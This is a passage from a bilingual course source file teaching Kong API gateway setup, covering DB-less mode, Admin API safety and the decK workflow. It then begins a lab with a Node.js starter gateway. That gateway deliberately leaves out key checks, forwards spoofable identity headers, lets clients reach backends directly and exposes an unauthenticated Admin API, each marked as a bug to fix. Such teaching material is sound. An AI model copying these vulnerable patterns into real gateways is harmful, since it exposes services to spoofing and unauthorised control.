<p>Khi gõ chuỗi lệnh trên ở máy mình, bạn sẽ thấy <code>GET http://127.0.0.1:8001/status</code> trả <code>HTTP 200 OK</code> kèm JSON thông số kết nối và bộ nhớ. Kế tiếp, lệnh <code>curl -i http://127.0.0.1:8000/api/rooms/list</code> kiểm chứng tận mắt <strong>mặt phẳng dữ liệu (Proxy)</strong> của Kong: nếu service thử ở cổng 3001 chưa bật, Kong sẽ trả <code>HTTP 502 Bad Gateway</code> (khớp đúng route nhưng upstream chưa chạy); khi bạn bật service nghe trên <code>0.0.0.0:3001</code>, chính lệnh đó trả <code>HTTP 200 OK</code> cùng nội dung <code>{"service":"rooms-service","path":"/list"}</code> (chứng tỏ <code>strip_path: true</code> đã cắt tiền tố <code>/api/rooms</code> trước khi chuyển tới <code>host.docker.internal:3001</code>). Tiếp đó, lệnh <code>POST /services</code> trả <code>HTTP 405</code> nhắc rằng chế độ DB-less chỉ đọc; lệnh <code>POST /config</code> trả <code>HTTP 201</code> kèm danh sách thực thể vừa nạp; và mở trình duyệt tới <code>http://localhost:8002</code> sẽ vào được <strong>Kong Manager</strong> hiển thị trực quan hai service và hai route của LabFlow. Mỗi lần sửa <code>kong.yml</code>, chạy <code>deck file validate kong.yml</code> giúp bắt lỗi cú pháp ngay trên máy và <code>deck gateway diff kong.yml --kong-addr http://127.0.0.1:8001</code> chỉ rõ từng dòng sắp đổi trước khi đẩy.</p>

<div class="pitfall co-tieu-de"><p><strong>Bẫy — chạy <code>deck gateway sync</code> với một tệp YAML còn thiếu nội dung mà không chạy <code>deck gateway diff</code> trước.</strong> Vì <code>sync</code> ép trạng thái thực trên Kong khớp <em>100%</em> với tệp YAML, mọi Service, Route hay Plugin đang sống mà không xuất hiện trong tệp sẽ bị <strong>xoá sạch</strong>. Hãy luôn chạy <code>deck file validate</code> rồi <code>deck gateway diff</code> và đọc kỹ từng dòng <code>deleting</code> trước khi đồng bộ.</p></div>

<h3>Ở công ty làm thế nào</h3>
<ul>
  <li><strong>Mọi cấu hình gateway đều nằm trong Git và có người review:</strong> đội ngũ lưu <code>kong.yml</code> (hoặc bộ tệp <code>decK</code> chia theo service) trong kho mã, chạy tự động <code>deck file validate</code> và <code>deck gateway diff</code> trên từng pull request trước khi gộp nhánh.</li>
  <li><strong>Thử trên staging trước khi đụng production:</strong> ghim cứng phiên bản ảnh (ví dụ <code>kong:3.9</code>, không dùng thẻ trôi nổi <code>latest</code>), áp cùng tệp cấu hình lên staging và chạy bộ smoke-test kiểm tra từng route cốt lõi trước.</li>
  <li><strong>Admin API không bao giờ mở ra Internet:</strong> cổng <code>8001</code>/<code>8444</code> nằm gọn trong mạng quản trị riêng sau VPN, tường lửa nội bộ, mTLS hoặc lớp RBAC (ở bản trả phí).</li>
  <li><strong>Mỗi client một khoá riêng có hạn và thu hồi được:</strong> tách rõ khoá cho web, app di động và từng đối tác để khi lộ chỉ thu hồi đúng một khoá mà không làm ảnh hưởng người khác.</li>
  <li><strong>Theo dõi độ trễ p95 và tỉ lệ 5xx theo từng route:</strong> dashboard tách rõ từng tuyến để phát hiện ngay sau một đợt nạp cấu hình nếu có route nào vọt lỗi <code>502</code>/<code>504</code>.</li>
  <li><strong>Canary luôn có tiêu chí quay lui viết sẵn:</strong> trước khi chuyển 5% lưu lượng sang bản backend mới, đội đã thống nhất ngưỡng 5xx hoặc độ trễ để lùi ngay về 0%.</li>
</ul>

<h3>Phỏng vấn viên sẽ hỏi</h3>
<ol>
  <li><strong>[Intern / Fresher] "Kong chạy được ở chế độ DB-less và chế độ Postgres. Hai chế độ này khác nhau chỗ nào, và với dự án Docker nhỏ em chọn cái nào?"</strong>
    <br /><em>Câu trả lời mẫu:</em> Chế độ DB-less (<code>KONG_DATABASE=off</code>) nạp toàn bộ service, route, plugin từ tệp YAML khai báo (<code>_format_version: "3.0"</code>) vào RAM; khởi động nhanh chỉ với 1 container và Admin API chỉ đọc trừ <code>POST /config</code>. Chế độ Postgres lưu cấu hình vào bảng PostgreSQL sau bước <code>kong migrations bootstrap</code>, cho phép Admin API và Kong Manager thêm/sửa trực tiếp từng thực thể. Với dự án Docker nhỏ em chọn DB-less vì nhẹ RAM, bớt điểm hỏng Postgres và quản lý sạch trong Git.
    <br /><em>Câu hỏi đào sâu "vì sao":</em> "Khi nào thì dự án bắt buộc phải chuyển từ DB-less sang Postgres?"
    <br /><em>Lỗi trả lời hay gặp:</em> Nói nhầm rằng "DB-less không làm được rate limiting" — thật ra DB-less vẫn chạy bình thường với <code>policy: local</code> hoặc <code>policy: redis</code>; chỉ riêng <code>policy: cluster</code> mới cần CSDL của Kong.</li>
  <li><strong>[Fresher → 1–2 năm] "Vì sao Kong tách cổng 8000 và cổng 8001, và chuyện gì xảy ra nếu dev ánh xạ <code>8001:8001</code> trên VPS công cộng?"</strong>
    <br /><em>Câu trả lời mẫu:</em> Cổng <code>8000</code> là mặt phẳng dữ liệu (Proxy) đón lưu lượng người dùng, còn cổng <code>8001</code> là mặt phẳng điều khiển (Admin API) quyết định toàn bộ route, khoá và plugin. Bản mã nguồn mở <code>kong:3.9</code> không có xác thực sẵn cho Admin API, còn cú pháp <code>8001:8001</code> của Docker mở ra <code>0.0.0.0</code> và vượt qua tường lửa UFW — nên bất kỳ ai quét cổng cũng có thể xoá <code>key-auth</code>, đọc khoá hoặc chèn route SSRF. Cách đúng là ánh xạ <code>127.0.0.1:8001:8001</code> ở máy cục bộ hoặc khoá trong mạng nội bộ sau VPN.
    <br /><em>Câu hỏi đào sâu "vì sao":</em> "Đã muốn khoá kín thì vì sao trong Compose vẫn phải đặt <code>KONG_ADMIN_LISTEN=0.0.0.0:8001</code> bên trong container?"
    <br /><em>Lỗi trả lời hay gặp:</em> Giữ <code>127.0.0.1</code> bên trong container rồi tưởng Docker bị hỏng không nối cổng được, hoặc mở <code>8001:8001</code> trên VPS mà đinh ninh UFW đã chặn hộ.</li>
  <li><strong>[1–2 năm] "Ở chế độ DB-less, vì sao gọi <code>POST /routes</code> bị lỗi còn <code>POST /config</code> lại được — và nếu tệp YAML đẩy lên bị lỗi tham chiếu service thì sao?"</strong>
    <br /><em>Câu trả lời mẫu:</em> DB-less coi cả tệp YAML là một ảnh chụp bất biến để không bao giờ có trạng thái nửa vời. Ghi lẻ <code>POST /routes</code> bị chặn với mã <code>405</code>, còn <code>POST /config</code> kiểm hợp lệ toàn bộ tệp trước rồi tráo bảng định tuyến trong RAM một lần duy nhất. Nếu tệp có route trỏ tới service không tồn tại, Kong trả <code>400</code> và giữ nguyên cấu hình cũ đang chạy nên người dùng không bị gián đoạn.
    <br /><em>Câu hỏi đào sâu "vì sao":</em> "Nếu container Kong bị khởi động lại sau khi vừa chạy <code>POST /config</code> thì thay đổi đó đi đâu?"
    <br /><em>Lỗi trả lời hay gặp:</em> Tưởng <code>POST /config</code> tự ghi đè xuống tệp <code>kong.yml</code> trên đĩa — thật ra nó chỉ đổi trong RAM, nên khởi động lại sẽ quay về bản trên đĩa nếu không cập nhật tệp trong Git/volume.</li>
  <li><strong>[3+ năm / System Design] "Đội em đang chạy Kong chế độ Postgres và thỉnh thoảng anh em vào Kong Manager sửa nóng route. Em sẽ xử lý thế nào để hết trôi cấu hình mà không làm chậm tốc độ phát hành?"</strong>
    <br /><em>Câu trả lời mẫu:</em> Bước một, chạy <code>deck gateway dump</code> xuất toàn bộ cấu hình đang chạy về Git làm mốc chuẩn. Bước hai, gắn <code>deck file validate</code> và <code>deck gateway diff</code> vào CI trên mọi PR để người review thấy rõ dòng nào sắp thêm/sửa/xoá. Bước ba, tự động chạy <code>deck gateway sync</code> khi gộp vào nhánh chính và khoá quyền ghi trên Kong Manager/Admin API production chỉ dành cho tài khoản CI, chấm dứt việc bấm tay ngoài luồng.
    <br /><em>Câu hỏi đào sâu "vì sao":</em> "Rủi ro lớn nhất ở lần đầu tiên chạy <code>deck gateway sync</code> trên một cụm Kong cũ là gì?"
    <br /><em>Lỗi trả lời hay gặp:</em> Quên <code>dump</code> đủ các route/consumer cũ trước khi <code>sync</code>, khiến <code>decK</code> xoá sạch các tuyến sản xuất chưa được ghi vào YAML.</li>
</ol>

<h3>🧪 Thực hành (15–20 phút)</h3>
<div class="callout ok">
  <ol>
    <li>Chạy <code>node chay/api-gateway-0-2-cai-dat/01-dbless-vs-db-admin-api.mjs</code> và đối chiếu đủ 9 dòng kết quả: <code>405</code> khi ghi lẻ <code>POST /routes</code> ở DB-less, <code>201</code> khi nạp nguyên tệp qua <code>POST /config</code>, <code>400</code> khi đẩy tệp hỏng mà route cũ vẫn trả <code>200</code>, và <code>200</code> sau khi khởi động lại ở chế độ Postgres.</li>
    <li>Mở tệp <code>chay/api-gateway-0-2-cai-dat/01-dbless-vs-db-admin-api.mjs</code>, thêm một route thứ ba vào thân gửi của bước <code>a5</code> (ví dụ <code>health-route</code> trỏ tới <code>rooms-svc</code> với <code>pathPrefix: '/api/health'</code>), rồi thêm một lệnh <code>fetch</code> kiểm tra <code>/api/health/ping</code> trả mã HTTP <code>200</code>.</li>
    <li>Chạy <code>node chay/api-gateway-0-2-cai-dat/02-admin-exposure-and-deck-diff.mjs</code>. Sau đó sửa <code>timeoutMs</code> của <code>rooms-route</code> trong biến <code>cleanGitYaml</code> từ <code>3000</code> thành <code>5000</code>, chạy lại và xác nhận <code>deck gateway diff</code> báo đúng 3 mục lệch, có thêm dòng <code>~ UPDATE route rooms-route (timeout 3000ms -&gt; 5000ms)</code>.</li>
    <li>Trên máy cá nhân có Docker, tạo thư mục <code>labflow-kong-0-2</code> chứa hai tệp <code>kong.yml</code> và <code>docker-compose.dbless.yml</code> trong bài rồi chạy <code>docker compose -f docker-compose.dbless.yml up -d</code>. Trước tiên kiểm tra <code>curl -i http://127.0.0.1:8001/status</code> trả <code>200</code> và <code>curl -i http://127.0.0.1:8000/api/rooms/list</code> trả <code>502 Bad Gateway</code> (vì service cổng 3001 chưa bật). Tiếp theo bật service thử ở cổng <code>3001</code> nghe trên <code>0.0.0.0</code> (Bước 0 ở mục 4) trong terminal thứ hai, gọi lại <code>curl -i http://127.0.0.1:8000/api/rooms/list</code> và xác nhận trả <code>HTTP 200</code> kèm <code>{"service":"rooms-service","path":"/list"}</code>, mở <code>http://localhost:8002</code> xem Kong Manager, rồi tắt service thử và dọn sạch bằng <code>docker compose -f docker-compose.dbless.yml down</code>.</li>
  </ol>
  <p><strong>Đạt khi:</strong> cả hai chương trình Node thoát với mã <code>0</code>, bản sửa Demo 2 in ra <code>3 drift item(s)</code> có dòng <code>~ UPDATE</code>, và container <code>kong:3.9</code> trên máy bạn trả <code>HTTP 200</code> tại <code>127.0.0.1:8001/status</code> (cổng 8001 chỉ gắn vào <code>127.0.0.1</code>) ĐỒNG THỜI chuyển tiếp thành công <code>curl -i http://127.0.0.1:8000/api/rooms/list</code> trả <code>HTTP 200</code> khi service thử <code>0.0.0.0:3001</code> đang chạy (<code>502</code> khi đã tắt).</p>
</div>

<h3>🗂 Thuật ngữ trong bài</h3>
<div class="kv-grid">
  <div class="kv"><span class="k">Data Plane vs Control Plane (Mặt phẳng dữ liệu vs điều khiển)</span><span class="v">Mặt phẳng dữ liệu (Proxy :8000/:8443) chuyển tiếp request API của người dùng; mặt phẳng điều khiển (Admin API :8001/:8444) kiểm tra và quản lý cấu hình cổng.</span></div>
  <div class="kv"><span class="k">DB-less mode (Chế độ không CSDL)</span><span class="v">Chạy Kong với <code>KONG_DATABASE=off</code> và nạp tệp YAML khai báo vào RAM — nhẹ, hợp Git, Admin API chỉ đọc trừ <code>POST /config</code>.</span></div>
  <div class="kv"><span class="k">Declarative configuration (Cấu hình khai báo)</span><span class="v">Mô tả trọn vẹn trạng thái mong muốn của service, route và plugin trong tệp YAML (<code>_format_version: "3.0"</code>) thay vì gọi từng lệnh thêm/sửa rời rạc.</span></div>
  <div class="kv"><span class="k">kong migrations bootstrap (Khởi tạo lược đồ Kong)</span><span class="v">Lệnh chạy một lần để tạo toàn bộ bảng cấu hình của Kong trong PostgreSQL trước khi khởi động Kong ở chế độ Postgres.</span></div>
  <div class="kv"><span class="k">Kong Manager (Giao diện quản trị Kong)</span><span class="v">Bảng điều khiển web chính thức trên cổng <code>8002</code> kết nối vào Admin API để quan sát trực quan (hoặc chỉnh sửa ở chế độ Postgres).</span></div>
  <div class="kv"><span class="k">decK (Công cụ dòng lệnh khai báo của Kong)</span><span class="v">CLI chính thức cung cấp bộ lệnh <code>validate</code>, <code>dump</code>, <code>diff</code> và <code>sync</code> giữ trạng thái Kong khớp với kho Git.</span></div>
  <div class="kv"><span class="k">Configuration drift (Trôi cấu hình)</span><span class="v">Tình trạng cấu hình đang chạy thật bị lệch khỏi bản lưu trong Git, thường do sửa tay trực tiếp không qua quy trình review.</span></div>
</div>

<h3>📌 Tóm tắt</h3>
<ul>
  <li><strong>Một container Kong có hai mặt phẳng tách biệt:</strong> cổng Proxy công khai <code>8000</code>/<code>8443</code> cho lưu lượng API, cổng Admin API nội bộ <code>8001</code>/<code>8444</code> để điều khiển, cùng giao diện Kong Manager trên cổng <code>8002</code>.</li>
  <li><strong>Mặc định dùng <code>kong:3.9</code> bản OSS ở chế độ DB-less:</strong> bật nhanh chỉ với 1 container, tiết kiệm RAM, quản lý sạch trong Git (<code>_format_version: "3.0"</code>), và từ chối nguyên khối nếu tệp cấu hình lỗi mà không làm đứt tuyến đang chạy.</li>
  <li><strong>Chỉ chuyển sang Postgres khi thật sự cần:</strong> cần ghi lẻ động qua Admin API, chỉnh trực tiếp trên Kong Manager, hoặc dùng plugin cần CSDL như <code>rate-limiting</code> với <code>policy: cluster</code> — và luôn chạy <code>kong migrations bootstrap</code> sau khi Postgres qua bước <code>healthcheck</code>.</li>
  <li><strong>Tuyệt đối không mở cổng Admin API <code>8001</code> ra Internet:</strong> bản OSS <code>kong:3.9</code> không có sẵn RBAC cho Admin API; đặt <code>KONG_ADMIN_LISTEN=0.0.0.0:8001</code> trong container nhưng phía máy thật luôn khoá <code>127.0.0.1:8001:8001</code>.</li>
  <li><strong>Tránh bẫy <code>localhost</code> trong Docker:</strong> service URL trong <code>kong.yml</code> phải dùng tên service Compose hoặc <code>host.docker.internal</code>, không dùng <code>localhost</code>.</li>
  <li><strong>Tập thói quen <code>decK</code> (<code>validate → diff → sync</code>)</strong> để bắt lỗi sớm, phát hiện trôi cấu hình do bấm tay và giữ mọi thay đổi cổng vào có lịch sử review trong Git.</li>
</ul>

<a class="link-card" href="https://developer.konghq.com/gateway/" target="_blank" rel="noopener">
  <span class="lc-ico">🦍</span>
  <span class="lc-body"><span class="lc-title">Kong Gateway — Tài liệu chính thức</span><span class="lc-sub">Tổng quan các cổng mặc định, quy tắc biến KONG_* và chế độ triển khai (lưu ý: tài liệu cập nhật tới 3.17; kiểm phạm vi OSS với kong:3.9).</span></span>
</a>
<a class="link-card" href="https://developer.konghq.com/gateway/db-less-mode/" target="_blank" rel="noopener">
  <span class="lc-ico">📄</span>
  <span class="lc-body"><span class="lc-title">Kong Gateway — Chế độ DB-less &amp; Cấu hình khai báo</span><span class="lc-sub">Giải thích chi tiết KONG_DATABASE=off, định dạng YAML _format_version: "3.0" và cơ chế nạp nguyên khối POST /config.</span></span>
</a>
<a class="link-card" href="https://developer.konghq.com/deck/" target="_blank" rel="noopener">
  <span class="lc-ico">🧰</span>
  <span class="lc-body"><span class="lc-title">decK — Công cụ CLI khai báo cho Kong</span><span class="lc-sub">Tài liệu chính thức về bộ lệnh deck file validate, deck gateway dump, diff và sync trong quy trình GitOps.</span></span>
</a>
<a class="link-card" href="https://api-security.owasp.org/editions/2023/en/0x11-t10" target="_blank" rel="noopener">
  <span class="lc-ico">🛡️</span>
  <span class="lc-body"><span class="lc-title">OWASP API Security Top 10 (2023)</span><span class="lc-sub">Lý do cấu hình sai bảo mật (lộ cổng quản trị) và SSRF nằm trong nhóm lỗ hổng API nguy hiểm nhất.</span></span>
</a>
<a class="link-card" href="https://engineering.fb.com/2021/10/05/networking-traffic/outage-details/" target="_blank" rel="noopener">
  <span class="lc-ico">🚨</span>
  <span class="lc-body"><span class="lc-title">Meta Engineering — Chi tiết sự cố ngày 04/10/2021</span><span class="lc-sub">Báo cáo kỹ thuật chính thức minh hoạ hậu quả khi một lệnh thay đổi cấu hình tầng mạng không được chặn kịp lan toàn hệ thống.</span></span>
</a>
</div>
`,
    },
    {
      title: "0.3 — 🧪 Lab 0 & Milestone 0: Harden a DB-less gateway and initialize your project|||0.3 — 🧪 Lab 0 & Mốc dự án 0: Vá cổng DB-less và khởi tạo dự án xuyên suốt",
      slug: "api-gateway-0-3-lab",
      type: "EXERCISE",
      isFreePreview: true,
      description: "Tổng hợp toàn bộ Chương 0 qua bài lab sửa 5 lỗi thật trên gateway mini (chấm tự động 10/10), dựng bản Kong 3.9 DB-less tương đương và hoàn thành Mốc dự án 0.",
      content: `
<div class="ml-en">
<span class="eyebrow">Section 0 · Lesson 0.3 · Lab &amp; Course Project Milestone 0</span>
<h2>Audit a broken DB-less gateway, pass all 10 checks, and launch Milestone 0</h2>
<p class="lead">Reading about gateways feels easy until you have to fix a broken front door yourself. In this hands-on lab you will repair five real Section 0 bugs on a runnable Node.js gateway, write the matching open-source Kong 3.9 DB-less setup, and lock in Milestone 0 of your ongoing course project.</p>

<div class="callout ok"><p>↪ Already covered in prerequisite courses: Docker port publishing &amp; host networking (<a href="/courses/docker/learn?lessonSlug=dk-8-2-cong-bo-cong">Docker 8.2</a>, <a href="/courses/docker/learn?lessonSlug=dk-8-4-toi-may-chu">Docker 8.4</a>), Nginx <code>proxy_pass</code> (<a href="/courses/nginx/learn?lessonSlug=nginx-3-1-proxy-pass">Nginx 3.1</a>) and API rate-limit headers (<a href="/courses/api-design/learn?lessonSlug=api-5-3-rate-limit">API Design 5.3</a>).</p></div>
<p><strong>Synthesizing Section 0 of this course:</strong> this lab combines everything from the four lessons above — the front-desk mental model &amp; project tracks (<a href="/courses/api-gateway/learn?lessonSlug=api-gateway-0-8-bat-dau-tai-day">0.8</a>), when you need a gateway vs a monolith (<a href="/courses/api-gateway/learn?lessonSlug=api-gateway-0-9-bat-dau-khi-nao-can">0.9</a>), Reverse Proxy vs Load Balancer vs Gateway vs Service Mesh (<a href="/courses/api-gateway/learn?lessonSlug=api-gateway-0-1-so-sanh">0.1</a>), and Kong 3.9 DB-less vs Postgres &amp; Admin API safety (<a href="/courses/api-gateway/learn?lessonSlug=api-gateway-0-2-cai-dat">0.2</a>) — without re-teaching the basics.</p>

<h3>Context &amp; your real-world ticket</h3>
<p>Imagine your first week as a backend intern on a small platform team. Another team member rushed out a prototype gateway for a two-service campus app — <strong>Campus Locker &amp; Equipment Hub</strong> (a Node.js equipment inventory service and a Spring Boot locker reservation stub) — before leaving for exams. Think of an office building where the new front-desk clerk forgot five critical rules at once: they point visitors to the wrong room number, never ask for visitor badges, let anyone walk past the turnstile 100 times a minute, trust whatever name badge a stranger wrote with a marker, and leave the master key cabinet unlocked in the lobby.</p>
<p>Your lead assigns you ticket <strong>GW-001</strong>: <em>"Do not ship this gateway until our 10-point automated audit passes, provide the equivalent Kong 3.9 DB-less Docker Compose files ready for Git review, and document why a gateway is justified here."</em></p>

<div class="note-ct"><strong>Why this ticket mirrors real production pain (from cuongthai.com &amp; Meta):</strong> on <code>cuongthai.com</code> (Cloudflare → Nginx → Docker Compose on one 6 GB RAM VPS), two real incidents proved why automated post-change checks matter: on 02/07/2026 an incomplete build went live without mounting <code>/api/v1/gifs</code> and returned <code>404</code> (leading to a mandatory GET smoke-test after every deploy), and on 18/08/2026 a wrong Alpine/musl Dockerfile broke Prisma&#39;s glibc engine and left the API returning <code>502</code> for about seven minutes. At global scale, Meta&#39;s 04/10/2021 outage showed how a single bad network configuration change that slips past automated validation can take down an entire system. Every check in today&#39;s lab is a guardrail against those exact failure modes.</div>

<div class="lz-stack">
  <div class="lz-layer"><span class="lz-k">Client / Grader</span><span class="lz-v">Calls public Proxy port <code>127.0.0.1:21430</code> (and attempts attacks on Admin <code>:21431</code> and backend <code>:21433</code>).</span></div>
  <div class="lz-layer"><span class="lz-k">API Gateway Data Plane</span><span class="lz-v">Proxy <code>:21430</code> — matches route, verifies <code>x-api-key</code>, enforces per-consumer rate limit, strips prefix, overwrites <code>x-consumer-id</code>, adds <code>X-Request-Id</code> and access log.</span></div>
  <div class="lz-layer"><span class="lz-k">API Gateway Control Plane</span><span class="lz-v">Admin API <code>:21431</code> — requires admin token (loopback-only on real Kong), rejects incremental <code>POST /routes</code> with <code>405</code> in DB-less mode, validates <code>POST /config</code> BEFORE swapping live state.</span></div>
  <div class="lz-layer"><span class="lz-k">Locked Upstream Services</span><span class="lz-v"><code>equipment-node</code> (<code>:21432</code>) and <code>lockers-spring</code> (<code>:21433</code>) — reject any direct request missing <code>x-internal-gateway-secret</code> with <code>403 Forbidden</code>.</span></div>
</div>

<h3>📋 Lab requirements (6 deliverables)</h3>
<ol>
  <li><strong>Predict before you run:</strong> inspect <code>chay/api-gateway-0-3-lab/01-starter-gateway.mjs</code> first and write down which of the 10 checks (<code>C1</code>–<code>C10</code>) you expect to fail and what HTTP status each bug will return — then run the script and compare.</li>
  <li><strong>Fix Bug 1 — Prefix stripping (<code>C2</code>):</strong> fix <code>equipment-route</code> so calling <code>/api/equipment/items</code> forwards <code>/items</code> to <code>equipment-node</code> and returns <code>200 OK</code> instead of <code>404</code>.</li>
  <li><strong>Fix Bug 2 — Door authentication &amp; per-consumer rate limiting (<code>C3</code>, <code>C4</code>):</strong> reject requests without a valid <code>x-api-key</code> using <code>401 Unauthorized</code>, and enforce each consumer&#39;s <code>limitPerMin</code> (<code>student-free</code> = 2/min, <code>club-pro</code> = 5/min), returning <code>429 Too Many Requests</code> with <code>RateLimit-*</code> and <code>Retry-After</code> headers (RFC 6585) when exceeded.</li>
  <li><strong>Fix Bug 3 — Identity spoofing &amp; backdoor bypass (<code>C5</code>, <code>C6</code>):</strong> overwrite any client-supplied <code>x-consumer-id</code> header with the verified consumer ID, attach <code>x-internal-gateway-secret</code> from the gateway, and make both backend services return <code>403 Forbidden</code> when called directly without that secret.</li>
  <li><strong>Fix Bug 4 &amp; Bug 5 — Hardened DB-less Admin API + observability (<code>C7</code>–<code>C10</code>):</strong> attach a unique <code>X-Request-Id</code> and emit one structured <code>[GW-ACCESS]</code> log line per request; require <code>x-admin-token</code> on Admin API (<code>403</code> if missing); reject incremental <code>POST /routes</code> in DB-less mode with <code>405</code>; validate candidate JSON in <code>POST /config</code> BEFORE replacing <code>liveConfig</code> so broken configs return <code>400</code> while existing routes stay <code>200 OK</code>.</li>
  <li><strong>Translate to Kong OSS <code>kong:3.9</code> DB-less &amp; complete Milestone 0:</strong> produce the matching <code>docker-compose.yml</code> (with Admin API safely locked to <code>127.0.0.1:8001:8001</code>) and declarative <code>kong.yml</code> (<code>_format_version: "3.0"</code>, OSS plugins only), plus initialize Milestone 0 of your chosen course project.</li>
</ol>

<div class="lz-flow">
  <div class="lz-step"><span class="lz-k">Step 1</span><span class="lz-t">Edit declarative YAML in Git</span><span class="lz-d">Change services, routes or plugins in <code>kong.yml</code> — never click-edit live production state.</span></div>
  <div class="lz-step"><span class="lz-k">Step 2</span><span class="lz-t">Validate before apply</span><span class="lz-d">Run schema &amp; reference validation (<code>deck file validate</code> / <code>validateDeclarativeConfig</code>). Reject broken refs with <code>400</code>.</span></div>
  <div class="lz-step"><span class="lz-k">Step 3</span><span class="lz-t">Atomic swap via POST /config</span><span class="lz-d">DB-less Kong swaps the whole in-memory routing table at once; if validation fails, live traffic stays untouched.</span></div>
  <div class="lz-step"><span class="lz-k">Step 4</span><span class="lz-t">Run automated smoke-test</span><span class="lz-d">Probe the declared <code>/healthz</code> route, core GET routes (with <code>x-api-key</code>), <code>401</code> without a key, and <code>403</code> on direct backend access before marking done.</span></div>
</div>

<h3>▶️ Runnable starter code — sample topic “Campus Locker &amp; Equipment Hub”</h3>
<p class="note-ct"><strong>Note on sample topic:</strong> the runnable starter and reference solution intentionally use <em>Campus Locker &amp; Equipment Hub</em> — NOT LabFlow Front Door or any of the four suggested variants — so you see every concrete engineering move without being handed a copy-paste answer for your own project. All Node.js outputs below were captured verbatim on the authoring machine (macOS arm64, Node v22.23.3 — single local run; millisecond timings vary on your machine).</p>

<p>Save and run the starter script <code>chay/api-gateway-0-3-lab/01-starter-gateway.mjs</code>. Every bug you need to fix is marked with a <code>BUG (TODO ...)</code> comment:</p>

<pre><code class="language-javascript"><span class="tok-comment">// chay/api-gateway-0-3-lab/01-starter-gateway.mjs</span>
<span class="tok-comment">// Starter Lab 0: "Campus Locker &amp; Equipment Hub" — 5 intentional bugs to fix.</span>
<span class="tok-comment">// Run with Node 22+: node chay/api-gateway-0-3-lab/01-starter-gateway.mjs</span>
import http from 'node:http';

const PORT_PROXY = 21430;
const PORT_ADMIN = 21431;
const PORT_EQUIPMENT = 21432;
const PORT_LOCKERS = 21433;

const INTERNAL_SECRET = 'hub-internal-secret-ch0';
const ADMIN_TOKEN = 'admin-local-token-ch0';

const listen = (server, port) =&gt;
  new Promise((resolve, reject) =&gt; {
    server.once('error', reject);
    server.listen(port, '127.0.0.1', () =&gt; resolve());
  });

const close = (server) =&gt;
  new Promise((resolve) =&gt; server.close(() =&gt; resolve()));

const readBody = (req) =&gt;
  new Promise((resolve) =&gt; {
    const chunks = [];
    req.on('data', (c) =&gt; chunks.push(c));
    req.on('end', () =&gt; resolve(Buffer.concat(chunks).toString('utf8')));
  });

<span class="tok-comment">// ---- 1. Two upstream services (Node.js + Spring Boot stub) ----</span>
const equipmentService = http.createServer((req, res) =&gt; {
  <span class="tok-comment">// BUG (TODO 3): accepts direct traffic without checking INTERNAL_SECRET</span>
  if (req.url === '/items') {
    res.writeHead(200, { 'content-type': 'application/json' });
    res.end(
      JSON.stringify({
        service: 'equipment-node',
        path: req.url,
        consumer: req.headers['x-consumer-id'] ?? 'anonymous',
        items: ['Oscilloscope-01', 'RaspberryPi-5'],
      })
    );
    return;
  }
  res.writeHead(404, { 'content-type': 'application/json' });
  res.end(JSON.stringify({ service: 'equipment-node', error: 'Not found', path: req.url }));
});

const lockersService = http.createServer((req, res) =&gt; {
  <span class="tok-comment">// BUG (TODO 3): accepts direct traffic without checking INTERNAL_SECRET</span>
  if (req.url === '/available') {
    res.writeHead(200, { 'content-type': 'application/json' });
    res.end(
      JSON.stringify({
        service: 'lockers-spring',
        path: req.url,
        consumer: req.headers['x-consumer-id'] ?? 'anonymous',
        lockers: ['B1-04', 'B1-09'],
      })
    );
    return;
  }
  res.writeHead(404, { 'content-type': 'application/json' });
  res.end(JSON.stringify({ service: 'lockers-spring', error: 'Not found', path: req.url }));
});

<span class="tok-comment">// ---- 2. Declarative state (DB-less mode) ----</span>
let liveConfig = {
  mode: 'db-less',
  services: {
    'equipment-svc': &#96;http://127.0.0.1:&#36;{PORT_EQUIPMENT}&#96;,
    'lockers-svc': &#96;http://127.0.0.1:&#36;{PORT_LOCKERS}&#96;,
  },
  routes: [
    <span class="tok-comment">// BUG (TODO 1): stripPath accidentally set to false -&gt; backend receives /api/equipment/items (404)</span>
    { name: 'equipment-route', prefix: '/api/equipment', service: 'equipment-svc', stripPath: false },
    { name: 'lockers-route', prefix: '/api/lockers', service: 'lockers-svc', stripPath: true },
  ],
  consumers: {
    'key-free-01': { id: 'student-free', limitPerMin: 2 },
    'key-pro-01': { id: 'club-pro', limitPerMin: 5 },
  },
};

<span class="tok-comment">// ---- 3. Buggy Starter Gateway Proxy (port 21430) ----</span>
const proxyServer = http.createServer(async (req, res) =&gt; {
  if (req.url === '/healthz') {
    res.writeHead(200, { 'content-type': 'application/json' });
    res.end(JSON.stringify({ status: 'ok', mode: liveConfig.mode }));
    return;
  }

  const route = liveConfig.routes.find((r) =&gt; req.url.startsWith(r.prefix));
  if (!route) {
    res.writeHead(404, { 'content-type': 'application/json' });
    res.end(JSON.stringify({ message: 'no Route matched with those values' }));
    return;
  }

  <span class="tok-comment">// BUG (TODO 2): skips API key verification and per-consumer rate limiting</span>
  const upstreamPath = route.stripPath ? req.url.slice(route.prefix.length) || '/' : req.url;
  const baseUrl = liveConfig.services[route.service];

  if (!baseUrl) {
    res.writeHead(502, { 'content-type': 'application/json' });
    res.end(JSON.stringify({ error: 'Bad Gateway: unknown upstream service' }));
    return;
  }

  <span class="tok-comment">// BUG (TODO 3): forwards client x-consumer-id untouched (header spoofing!)</span>
  <span class="tok-comment">// BUG (TODO 5): no X-Request-Id header and no structured access log</span>
  const headers = {};
  if (req.headers['x-consumer-id']) {
    headers['x-consumer-id'] = String(req.headers['x-consumer-id']);
  }

  try {
    const upstream = await fetch(&#96;&#36;{baseUrl}&#36;{upstreamPath}&#96;, { headers });
    const body = await upstream.text();
    res.writeHead(upstream.status, { 'content-type': 'application/json' });
    res.end(body);
  } catch {
    res.writeHead(502, { 'content-type': 'application/json' });
    res.end(JSON.stringify({ error: 'Bad Gateway: upstream unreachable' }));
  }
});

<span class="tok-comment">// ---- 4. Buggy Starter Admin API (port 21431) ----</span>
const adminServer = http.createServer(async (req, res) =&gt; {
  <span class="tok-comment">// BUG (TODO 4a): no admin token check</span>
  if (req.method === 'GET' &amp;&amp; req.url === '/status') {
    res.writeHead(200, { 'content-type': 'application/json' });
    res.end(
      JSON.stringify({
        mode: liveConfig.mode,
        services: Object.keys(liveConfig.services).length,
        routes: liveConfig.routes.length,
      })
    );
    return;
  }

  <span class="tok-comment">// BUG (TODO 4b): wrongly accepts incremental POST /routes in DB-less mode</span>
  if (req.method === 'POST' &amp;&amp; req.url === '/routes') {
    const body = JSON.parse((await readBody(req)) || '{}');
    liveConfig.routes.push(body);
    res.writeHead(201, { 'content-type': 'application/json' });
